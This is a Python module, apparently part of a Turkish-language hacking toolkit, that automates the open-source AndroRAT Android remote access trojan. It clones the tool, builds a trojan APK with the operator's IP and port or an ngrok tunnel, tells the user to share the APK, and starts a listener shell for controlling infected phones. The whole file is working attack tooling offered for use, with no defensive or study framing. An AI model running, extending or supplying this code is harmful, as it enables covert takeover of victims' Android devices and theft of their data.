#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SQL VEYAT — RAT #1: AndroRAT sarma (V2.200.0).

Açık kaynak karma9874/AndroRAT'ı otomatik kurar, APK derler (Java+apktool
gömülü) ve dinleyiciyi başlatır. Termux'ta çalışır (openjdk gerekir).

Akış:  kurulum → IP/port → APK derle → APK'yı paylaş → dinleyici (shell).
"""

import os
import shutil
import subprocess

DIZIN = os.path.expanduser("~/androrat")
REPO = "https://github.com/karma9874/AndroRAT.git"


def _kurulu():
    return os.path.exists(os.path.join(DIZIN, "androRAT.py"))


def _kur(console):
    console.print("\n[bold #ff1744]📦 AndroRAT kurulumu[/]")
    if _kurulu():
        console.print("  [bold #00ff41]✔[/] Zaten kurulu")
        return True
    if not shutil.which("java"):
        console.print("  [bold #ff1744]✘ Java yok. Termux: pkg install openjdk-17[/]")
        return False
    console.print("  [bold #ffe600]⏳[/] İndiriliyor...")
    try:
        p = subprocess.run(["git", "clone", "--depth", "1", REPO, DIZIN],
                           capture_output=True, text=True, timeout=180)
        if p.returncode != 0:
            console.print(f"  [bold #ff1744]✘ {p.stderr[:200]}[/]")
            return False
        subprocess.run(["pip", "install", "-q", "-r",
                        os.path.join(DIZIN, "requirements.txt")],
                       capture_output=True, timeout=180)
    except Exception as e:
        console.print(f"  [bold #ff1744]✘ {e}[/]")
        return False
    console.print("  [bold #00ff41]✔ Kuruldu[/]")
    return True


def _sunucu_ip():
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def ekran(console):
    from rich.panel import Panel
    from rich import box
    while True:
        console.clear()
        metin = (
            "[bold #ff1744]🐀 ANDRORAT — RAT #1[/]\n\n"
            "  Java tabanlı Android RAT. APK derler, dinleyici açar.\n"
            "  [dim]Gereksinim: openjdk-17 (pkg install openjdk-17)[/]\n\n"
            "  [bold #ff1744][1][/]  📦 Kur / güncelle\n"
            "  [bold #ff1744][2][/]  🔨 APK derle (IP/port ile)\n"
            "  [bold #ff1744][3][/]  🎧 Dinleyici başlat (shell)\n"
            "  [bold #ff1744][4][/]  🌐 ngrok ile derle (internet)\n"
            "  [bold #ffe600][0][/]  GERİ\n"
        )
        console.print(Panel(metin, title="ANDRORAT", box=box.DOUBLE,
                            border_style="bold #ff1744", padding=(1, 2)))
        secim = console.input("[bold #ff1744]→[/] Seçim: ").strip()
        if secim == "0":
            return
        if secim == "1":
            _kur(console)
            console.input("Enter...")
        elif secim in ("2", "4"):
            if not _kurulu() and not _kur(console):
                console.input("Enter...")
                continue
            ip = _sunucu_ip()
            port = console.input(f"  Port (varsayılan 8000): ").strip() or "8000"
            ad = console.input("  APK adı (varsayılan karma.apk): ").strip() or "karma.apk"
            if secim == "4":
                cmd = ["python", "androRAT.py", "--build", "--ngrok", "-p", port, "-o", ad]
            else:
                ip_g = console.input(f"  IP (varsayılan {ip}): ").strip() or ip
                cmd = ["python", "androRAT.py", "--build", "-i", ip_g, "-p", port, "-o", ad]
            console.print(f"  [bold #ffe600]⏳ Derleniyor...[/]")
            try:
                subprocess.run(cmd, cwd=DIZIN)
                apk = os.path.join(DIZIN, ad)
                if os.path.exists(apk):
                    console.print(f"  [bold #00ff41]✔ APK: {apk}[/]")
            except Exception as e:
                console.print(f"  [bold #ff1744]✘ {e}[/]")
            console.input("Enter...")
        elif secim == "3":
            if not _kurulu():
                console.print("  [bold #ff1744]✘ Önce kur (1).[/]")
                console.input("Enter...")
                continue
            ip = console.input(f"  Dinleme IP (varsayılan 0.0.0.0): ").strip() or "0.0.0.0"
            port = console.input("  Port (varsayılan 8000): ").strip() or "8000"
            console.print("  [dim]Ctrl+C ile çık.[/]")
            try:
                subprocess.run(["python", "androRAT.py", "--shell", "-i", ip, "-p", port],
                               cwd=DIZIN)
            except KeyboardInterrupt:
                pass
            console.input("Enter...")
